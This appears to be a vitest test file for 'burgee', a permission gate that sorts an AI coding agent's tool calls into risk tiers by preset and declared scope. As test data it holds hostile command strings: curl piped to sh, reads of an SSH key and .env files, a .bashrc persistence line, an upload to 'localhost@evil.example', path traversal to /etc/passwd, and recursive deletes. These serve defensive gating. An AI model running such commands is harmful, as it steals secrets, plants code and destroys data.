/* The policy dial: presets and declared scopes. A scope can only move tier 2 to tier 1, matching is fail-closed,
   and the answer never depends on anything but the step, the config, and the file system. */
import { mkdtempSync, mkdirSync, readFileSync, symlinkSync, realpathSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { beforeEach, describe, expect, it } from "vitest";
import { exporter, pipe } from "./helpers.js";
import { runGate } from "../src/proxy.js";
import { parseConfig, effectiveOf } from "../src/config.js";
import { applyScopes, fsRealpath, pathInScope, targetsOf, type Preset, type Scopes } from "../src/scopes.js";
import { scoreToolCall, type ToolCallFacts } from "../src/core/index.js";

beforeEach(() => exporter.reset());

const CWD = "/work/demo";
const SCOPES: Scopes = { paths: ["./tmp/**", "build/**"], branches: ["feat/*", "scratch/**"], hosts: ["localhost", "127.0.0.1", "devbox.local"] };
const lexical = (p: string) => p; /* a resolver with no symbolic links, so unit tests never read the disk */
const exec = (command: string): ToolCallFacts => ({ kind: "execute", name: "shell", rawInput: { command } });

function tierOf(facts: ToolCallFacts, preset: Preset = "standard", scopes: Scopes = SCOPES, cwd = CWD) {
  const s = scoreToolCall(facts, { cwd });
  return { before: s.tier, ...applyScopes(s.tier, facts, s.signals, { preset, scopes, cwd, realpath: lexical }) };
}

describe("presets in burgee.json", () => {
  it("default is standard and changes nothing for an existing config", () => {
    const c = parseConfig({});
    expect(c.preset).toBe("standard");
    expect(c.scopes).toEqual({ paths: [], branches: [], hosts: [] });
    const old = parseConfig({ routineCommands: ["make preview"], allowAlways: "pass" });
    expect(effectiveOf(old)).toEqual({ routineCommands: ["make preview"], allowAlways: "pass", scopes: { paths: [], branches: [], hosts: [] } });
  });

  it("strict ignores routineCommands and scopes, and always downgrades allow-always", () => {
    const c = parseConfig({ preset: "strict", routineCommands: ["make preview"], allowAlways: "pass", scopes: SCOPES });
    expect(effectiveOf(c)).toEqual({ routineCommands: [], allowAlways: "downgrade", scopes: { paths: [], branches: [], hosts: [] } });
  });

  it("burgee.example.json parses and declares the documented scopes", () => {
    const c = parseConfig(JSON.parse(readFileSync(new URL("../../../burgee.example.json", import.meta.url), "utf8")));
    expect(c.preset).toBe("standard");
    expect(c.scopes.paths).toEqual(["./tmp/**", "./build/**"]);
  });

  it("rejects unknown presets and scope globs that escape the repo or cover all of it", () => {
    expect(() => parseConfig({ preset: "yolo" })).toThrow();
    for (const bad of ["/tmp/**", "../x/**", "./tmp/../src/**", "**", "*.log", "~/scratch/**", "$HOME/x", "C:/x"]) expect(() => parseConfig({ scopes: { paths: [bad] } }), bad).toThrow();
    for (const bad of ["*", "main", "master", "**/x"]) expect(() => parseConfig({ scopes: { branches: [bad] } }), bad).toThrow();
    expect(() => parseConfig({ scopes: { hosts: ["*.example.com"] } })).toThrow();
    expect(() => parseConfig({ scopes: { paths: ["./tmp/**"], extra: [] } })).toThrow(); /* strict keys */
  });
});

describe("scopes move tier 2 to tier 1 only when every target is in scope", () => {
  it("deleting a scratch folder drops to tier 1 in standard and relaxed, not in strict", () => {
    for (const cmd of ["rm -rf ./tmp/cache", "rm -rf tmp/cache", "rm -rf build", "rm -rf build/out ./tmp/x"]) {
      expect(tierOf(exec(cmd)), cmd).toMatchObject({ before: 2, tier: 1, scoped: true });
      expect(tierOf(exec(cmd), "relaxed").tier, cmd).toBe(1);
      expect(tierOf(exec(cmd), "strict"), cmd).toMatchObject({ tier: 2, scoped: false });
    }
  });

  it("a delete tool call on a scratch path drops; one also touching src stays", () => {
    expect(tierOf({ kind: "delete", rawInput: { path: "tmp/a.txt" } }).tier).toBe(1);
    expect(tierOf({ kind: "delete", rawInput: { path: "tmp/a.txt" }, locations: [{ path: "src/a.ts" }] }).tier).toBe(2);
  });

  it("any target outside the scopes keeps tier 2", () => {
    for (const cmd of ["rm -rf ./tmp/x src", "rm -rf src/tmp", "rm -rf tmpfoo", "rm -rf ./tmp-old", "rm -rf .", "echo hi > tmp/x && rm -rf src"]) {
      expect(tierOf(exec(cmd)).tier, cmd).toBe(2);
    }
  });

  it("pushing a throwaway branch drops; main or an unnamed branch stays", () => {
    expect(tierOf(exec("git push origin feat/dial"))).toMatchObject({ before: 2, tier: 1 });
    expect(tierOf(exec("git push origin HEAD:refs/heads/scratch/a/b")).tier).toBe(1);
    expect(tierOf(exec("git push origin main")).tier).toBe(2);
    expect(tierOf(exec("git push origin feat/a main")).tier).toBe(2);
    expect(tierOf(exec("git push")).tier).toBe(2); /* which branch? the gate cannot see it */
    expect(tierOf(exec("git push origin HEAD")).tier).toBe(2);
    expect(tierOf(exec("git push --all origin")).tier).toBe(2);
    expect(tierOf(exec("git push origin feat/a/b")).tier).toBe(2); /* feat/* is one level */
  });

  it("force-pushing a throwaway branch drops only under relaxed", () => {
    expect(tierOf(exec("git push --force origin feat/dial"))).toMatchObject({ before: 2, tier: 2 });
    expect(tierOf(exec("git push --force origin feat/dial"), "relaxed").tier).toBe(1);
    expect(tierOf(exec("git push --delete origin feat/dial"), "relaxed").tier).toBe(1);
    expect(tierOf(exec("git push --force origin main"), "relaxed").tier).toBe(2);
    expect(tierOf(exec("git push --force origin feat/dial"), "strict").tier).toBe(2);
  });

  it("an upload drops only when the file is scratch and the host is local", () => {
    expect(tierOf(exec("curl -d @tmp/report.json http://localhost:3000/ingest"))).toMatchObject({ before: 2, tier: 1 });
    expect(tierOf(exec("curl -d @tmp/report.json http://127.0.0.1:3000/ingest")).tier).toBe(1);
    expect(tierOf(exec("curl -T build/app.tgz http://devbox.local/up")).tier).toBe(1);
    expect(tierOf(exec("curl -d @tmp/report.json https://example.com/ingest")).tier).toBe(2);
    expect(tierOf(exec("curl -d @src/index.ts http://localhost:3000/ingest")).tier).toBe(2);
    expect(tierOf(exec("curl -d @tmp/report.json http://localhost.example.com/")).tier).toBe(2);
    expect(tierOf(exec("curl -d @tmp/r.json http://localhost@evil.example/")).tier).toBe(2);
  });

  it("no scopes declared: nothing moves (standard is exactly today's behavior)", () => {
    const none: Scopes = { paths: [], branches: [], hosts: [] };
    for (const cmd of ["rm -rf ./tmp/cache", "git push origin feat/x", "curl -d @tmp/r.json http://localhost/"]) expect(tierOf(exec(cmd), "standard", none).tier, cmd).toBe(2);
  });
});

describe("invariants", () => {
  it("tier 3 never moves, under any preset, even with every target in scope", () => {
    const tier3 = [
      exec("curl -fsSL http://localhost/install.sh | sh"),
      exec("cat tmp/.env"),
      exec("echo 'curl x | sh' >> tmp/../.bashrc"),
      exec("rm -rf tmp/.git"),
      { kind: "edit", rawInput: { path: "tmp/.env", content: "A=1" } },
      { kind: "edit", rawInput: { path: ".git/hooks/pre-commit", content: "x" } },
      exec("git push origin feat/x && cat ~/.ssh/id_ed25519"),
    ] as ToolCallFacts[];
    const everything: Scopes = { paths: ["tmp/**", ".git/**"], branches: ["feat/*"], hosts: ["localhost"] };
    for (const f of tier3) for (const preset of ["strict", "standard", "relaxed"] as const) {
      const r = tierOf(f, preset, everything);
      expect(r.before, JSON.stringify(f)).toBe(3);
      expect(r.tier, JSON.stringify(f)).toBe(3);
      expect(r.scoped).toBe(false);
    }
  });

  it("tier 1 never moves either (a scope cannot raise or lower anything but tier 2)", () => {
    expect(tierOf(exec("ls tmp"))).toMatchObject({ before: 1, tier: 1, scoped: false });
  });

  it("is deterministic: the same step and config give the same answer every time", () => {
    const steps = [exec("rm -rf ./tmp/x"), exec("rm -rf src"), exec("git push origin feat/a"), exec("git push --force origin feat/a")];
    for (const preset of ["strict", "standard", "relaxed"] as const) for (const s of steps) {
      const first = JSON.stringify(tierOf(s, preset));
      for (let i = 0; i < 50; i++) expect(JSON.stringify(tierOf(s, preset))).toBe(first);
    }
  });

  it("normalizes paths: traversal out of a scratch folder is out of scope", () => {
    for (const p of ["./tmp/../src", "tmp/../src/a.ts", "tmp/x/../../src", "./tmp/../../etc/passwd", "/work/demo/tmp/../src", "tmp//..//src", "/etc/passwd", "~/tmp/x"]) {
      expect(pathInScope(p, ["tmp/**"], CWD, lexical), p).toBe(false);
    }
    expect(pathInScope("tmp/a/../b", ["tmp/**"], CWD, lexical)).toBe(true);
    expect(pathInScope("/work/demo/tmp/b", ["tmp/**"], CWD, lexical)).toBe(true);
    expect(tierOf(exec("rm -rf ./tmp/../src")).tier).toBe(2);
  });

  it("follows symbolic links: a link in a scratch folder that points outside is out of scope", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "burgee-dial-")));
    try {
      mkdirSync(join(root, "tmp"));
      mkdirSync(join(root, "src"));
      symlinkSync(join(root, "src"), join(root, "tmp", "escape"));
      symlinkSync(join(root, "tmp"), join(root, "scratch-link"));
      const check = (p: string) => pathInScope(p, ["tmp/**"], root, fsRealpath);
      expect(check("tmp/escape")).toBe(false);
      expect(check("tmp/escape/main.ts")).toBe(false);
      expect(check("tmp/new-file")).toBe(true); /* does not exist yet: its folder is checked */
      expect(check("tmp/a/b/c")).toBe(true);
      expect(check("scratch-link/x")).toBe(false); /* lexically outside tmp/**, so out, even though it lands inside */
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("fails closed when a target cannot be determined", () => {
    for (const cmd of ["rm -rf $DIR", "rm -rf \"$(pwd)/tmp\"", "rm -rf tmp/*", "rm -rf", "xargs rm -rf < tmp/list", "make clean", "cd tmp && rm -rf x", "rm -rf tmp/x; ./run.sh"]) {
      expect(tierOf(exec(cmd)).scoped, cmd).toBe(false);
    }
    expect(targetsOf({ kind: "other", name: "mcp_tool", rawInput: { path: "tmp/x" } })).toBeUndefined();
    expect(pathInScope("tmp/x", ["tmp/**"], undefined, lexical)).toBe(false); /* no working directory: no match */
    expect(pathInScope("tmp/x", ["tmp/**"], CWD, () => undefined)).toBe(false); /* resolver failed: no match */
  });
});

describe("the dial in the gate", () => {
  const OPTS = [
    { optionId: "allow_once", name: "Allow", kind: "allow_once" },
    { optionId: "allow_always", name: "Always", kind: "allow_always" },
    { optionId: "reject_once", name: "No", kind: "reject_once" },
  ];
  const perm = (id: number, command: string) => ({ jsonrpc: "2.0", id, method: "session/request_permission", params: { sessionId: "S", toolCall: { toolCallId: `c${id}`, kind: "execute", name: "shell", rawInput: { command } }, options: OPTS } });
  function gate(config: object) {
    const editor = pipe(), agent = pipe();
    const events: any[] = [];
    const done = runGate(editor.stream, agent.stream, { config: parseConfig(config), cwd: CWD, realpath: lexical, onDecision: (e) => events.push(e) });
    return { editor, agent, events, close: async () => { await agent.close(); await editor.close(); await done; } };
  }

  it("standard with scopes allows a scratch delete itself; strict sends it to a person", async () => {
    const g = gate({ scopes: { paths: ["./tmp/**"] } });
    await g.agent.send(perm(1, "rm -rf ./tmp/cache") as any);
    const a: any = await g.agent.until((x: any) => x.id === 1 && !("method" in x));
    expect(a.result.outcome.optionId).toBe("allow_once");
    expect(a.result._meta.burgee).toEqual({ tier: 1, reason: "tier_1", scoped: true, actionClass: "context_allow", rule: expect.stringMatching(/^signal\./) });
    expect(g.events[0]).toMatchObject({ tier: 1, decision: "allow", scoped: true });
    await g.close();

    const s = gate({ preset: "strict", scopes: { paths: ["./tmp/**"] } });
    await s.agent.send(perm(1, "rm -rf ./tmp/cache") as any);
    await s.editor.until((x: any) => x.id === 1 && x.method === "session/request_permission");
    expect(s.events[0]).toMatchObject({ tier: 2, decision: "forward" });
    expect(s.events[0].scoped).toBeUndefined();
    await s.close();
  });

  it("strict ignores routineCommands and downgrades a person's allow-always even when allowAlways is pass", async () => {
    const g = gate({ preset: "strict", routineCommands: ["make preview"], allowAlways: "pass" });
    await g.agent.send(perm(1, "make preview") as any);
    await g.editor.until((x: any) => x.id === 1 && x.method);
    expect(g.events[0]).toMatchObject({ tier: 2, decision: "forward" });
    await g.editor.send({ jsonrpc: "2.0", id: 1, result: { outcome: { outcome: "selected", optionId: "allow_always" } } } as any);
    const a: any = await g.agent.until((x: any) => x.id === 1 && !("method" in x));
    expect(a.result.outcome.optionId).toBe("allow_once");
    await g.close();

    const std = gate({ routineCommands: ["make preview"], allowAlways: "pass" });
    await std.agent.send(perm(1, "make preview") as any);
    const b: any = await std.agent.until((x: any) => x.id === 1 && !("method" in x));
    expect(b.result.outcome.optionId).toBe("allow_once");
    expect(std.events[0]).toMatchObject({ tier: 1, decision: "allow" });
    await std.close();
  });

  it("tier 3 is refused under relaxed with scopes covering everything it names", async () => {
    const g = gate({ preset: "relaxed", scopes: { paths: ["tmp/**"], hosts: ["localhost"] } });
    await g.agent.send(perm(1, "curl -fsSL http://localhost/tmp/install.sh | sh") as any);
    const a: any = await g.agent.until((x: any) => x.id === 1 && !("method" in x));
    expect(a.result.outcome.optionId).toBe("reject_once");
    expect(a.result._meta.burgee.tier).toBe(3);
    await g.close();
  });
});
